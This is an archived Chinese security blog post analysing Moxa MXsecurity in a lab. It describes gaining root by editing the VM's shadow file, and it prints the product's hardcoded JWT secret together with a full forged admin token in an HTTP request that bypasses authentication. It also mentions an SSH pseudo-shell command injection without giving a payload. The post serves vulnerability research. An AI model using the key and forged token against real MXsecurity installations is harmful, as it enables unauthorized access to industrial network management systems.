---
title: Moxa MXsecurity 硬编码认证绕过/SSH伪shell命令注入 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/mxsecurity-command-injection-and-hardcoded-credential
published_at: '2023-05-26'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- bypass
- python
- jwt
- RCE
summary: 登录ssh 用admin用户登录只有一个cli程序，不是bash，需要挂载vmdk修改/etc/shadow文件，改掉user1用户的密码。
license: 版权归原作者所有
content_hash: sha256:88d92443416e50f3ec161bc42ab14a1289ccb1e18d03956c9190a833340a3d9f
---

> **原文标题**：Moxa MXsecurity 硬编码认证绕过/SSH伪shell命令注入 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/mxsecurity-command-injection-and-hardcoded-credential>
> **发布日期**：2023-05-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Moxa MXsecurity 硬编码认证绕过/SSH伪shell命令注入

登录ssh 用admin用户登录只有一个cli程序，不是bash，需要挂载vmdk修改/etc/shadow文件，改掉user1用户的密码。

Y4er2023年5月26日2 分钟阅读

[#bypass](/tags/bypass/)[#python](/tags/python/)[#jwt](/tags/jwt/)[#RCE](/tags/RCE/)

文章目录

[下载和安装](#下载和安装)[登录ssh](#登录ssh)[源码](#源码)[jwt硬编码key](#jwt硬编码key)[SSH伪shell命令注入](#ssh伪shell命令注入)

## 下载和安装

<https://www.moxa.com/en/products/industrial-network-infrastructure/network-management-software/mxsecurity-series?viewmode=0#resources>

<https://moxa.com/getmedia/8e5b2588-de24-4bb1-ae58-16354ee70662/moxa-mxsecurity-series-manual-v1.0.pdf>

## 登录ssh

用admin用户登录只有一个cli程序，不是bash，需要挂载vmdk修改/etc/shadow文件，改掉user1用户的密码。

```
user1:$6$xPyopDlu$p3jdHPn3XG8OToD6acaXPBtVQgIvx.fUor0rJEtL0qgLqfPDcPvKlC0eDa77P5afST3Hrg7DFlPQrdqAHSisY1:19188:0:99999:7:::
```

密码为`qwe123!@#`

然后用user1用户登录，sudo过去就是root了

![image.png](./images/01.webp)

## 源码

docker 启动的，从docker cp出来即可

```bash
[root@mxsecurity user1]# docker ps
CONTAINER ID   IMAGE                           COMMAND                  CREATED         STATUS                   PORTS                                                                                  NAMES
0173ff8b578c   nsm-web                         "python3 -u run.py"      8 minutes ago   Up 8 minutes             0.0.0.0:443->443/tcp, :::443->443/tcp                                                  nsm-web
eb9dcdd27d4b   nsm-receiver                    "python3 -u run.py"      8 minutes ago   Up 8 minutes                                                                                                    nsm-receiver
44dc99289cb6   eclipse-mosquitto:1.6-openssl   "/docker-entrypoint.…"   8 minutes ago   Up 8 minutes             0.0.0.0:1883->1883/tcp, :::1883->1883/tcp, 0.0.0.0:8883->8883/tcp, :::8883->8883/tcp   nsm-broker
d2175f582fac   cturra/ntp                      "/bin/sh /opt/startu…"   8 minutes ago   Up 8 minutes (healthy)   0.0.0.0:123->123/udp, :::123->123/udp                                                  nsm-ntp
[root@mxsecurity user1]# docker cp 0173ff8b578c:/app/ /tmp/
```

## jwt硬编码key

```python
APP.config["JWT_SECRET_KEY"] = "MXsecurity secret key"
APP.config["JWT_ACCESS_TOKEN_EXPIRES"] = timedelta(days=1)
APP.config["JWT_TOKEN_LOCATION"] = ["headers", "cookies"]
JWT = JWTManager(APP)
```

伪造一个

```http
GET /api/v1/system/status HTTP/1.1
Host: 172.16.16.204
Sec-Ch-Ua: "Google Chrome";v="113", "Chromium";v="113", "Not-A.Brand";v="24"
Dnt: 1
Sec-Ch-Ua-Mobile: ?0
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJmcmVzaCI6ZmFsc2UsImlhdCI6MTY4NTA2NTY0OCwianRpIjoiNjM0OTZmMzQtMjIzYi00MWE0LTg3MzMtNWEyMDZlMWM1NTQxIiwidHlwZSI6ImFjY2VzcyIsInN1YiI6eyJ1c2VySWQiOiIxOTc4MjdkNC1mZjk5LTRlOTktOWVmOC03MTkzYTdhYWIzYTIiLCJ1c2VybmFtZSI6ImEiLCJkZXNjcmlwdGlvbiI6InJvb3QiLCJpc1Jvb3QiOnRydWUsInJvbGUiOnsicm9sZUlkIjoxLCJuYW1lIjoiQWRtaW4iLCJkZXNjcmlwdGlvbiI6IkFkbWluIiwicGVybWlzc2lvbkxpc3QiOlt7InBlcm1pc3Npb25JZCI6MSwiaWQiOiJkYXNoYm9hcmQiLCJ2YWx1ZSI6Mn0seyJwZXJtaXNzaW9uSWQiOjIsImlkIjoic3lzdGVtIiwidmFsdWUiOjJ9LHsicGVybWlzc2lvbklkIjozLCJpZCI6Im1hbmFnZW1lbnQiLCJ2YWx1ZSI6Mn0seyJwZXJtaXNzaW9uSWQiOjQsImlkIjoiZGV2aWNlQ29uZmlndXJhdGlvbiIsInZhbHVlIjoyfSx7InBlcm1pc3Npb25JZCI6NSwiaWQiOiJsb2dnaW5nIiwidmFsdWUiOjJ9LHsicGVybWlzc2lvbklkIjo2LCJpZCI6ImFib3V0IiwidmFsdWUiOjJ9XX0sInJlc2V0TW9kZSI6ImRvbmUiLCJsb2dpbmVkQXQiOiIyMDIzLTA1LTI2VDAxOjQ3OjI4WiIsImxvZ2luZWRUaW1lIjoxNjg1MDY1NjQ4LCJhdXRvTG9nb3V0VGltZSI6OTAwfSwibmJmIjoxNjg1MDY1NjQ4LCJjc3JmIjoiYWI3YjliMjctNjM4Ny00MDYzLWIxZmItZDc0OGRiNDcxZWE2IiwiZXhwIjoyNjk1MTUyMDQ4fQ.sO6cu-ly2D6e7ZctlVuBcF4CkNmZvbMuwQU7U-xyM2g
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Skiploading: true
Sec-Ch-Ua-Platform: "Windows"
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://172.16.16.204/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,ga;q=0.6
Connection: close
```

![image.png](./images/02.webp)

## SSH伪shell命令注入

我刚开始还以为是web上的命令注入，然后仔细看了看通告，发现是/bin/cli程序的命令注入

![image.png](./images/03.webp)

我的评价是十分鸡肋。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**Nacos Hessian 反序列化 RCE**](/posts/nacos-hessian-rce/)

[下一篇 →**Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE**](/posts/trend-micro-mobile-security-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月17日1 分钟阅读

## [Python pth文件写入getshell](/posts/python-pth-file-write-getshell/)

python的site模块支持"Site-specific configuration hook"的功能，这个功能点本身是用来将特定路径加入模块搜索路径。该模块在初始化期间自动导入。

[#python](/tags/python/)[#RCE](/tags/RCE/)

[→](/posts/python-pth-file-write-getshell/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年10月26日2 分钟阅读

## [Apache ActiveMQ RCE](/posts/apache-activemq-rce/)

这里可以调用任意类的一个string类型的有参公有构造函数，很容易想到ClassPathXmlApplicationContext。

[#ActiveMQ](/tags/ActiveMQ/)[#RCE](/tags/RCE/)

[→](/posts/apache-activemq-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年9月26日1 分钟阅读

## [CVE-2023-42793 JetBrains TeamCity 权限绕过](/posts/cve-2023-42793-jetbrains-teamcity-auth-bypass-rce/)

唯一作用就是从RequestInterceptors对象中拿到myPreHandlingDisabled字段值，然后移除掉//RPC2。

[#TeamCity](/tags/TeamCity/)[#JetBrains](/tags/JetBrains/)[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)

[→](/posts/cve-2023-42793-jetbrains-teamcity-auth-bypass-rce/)
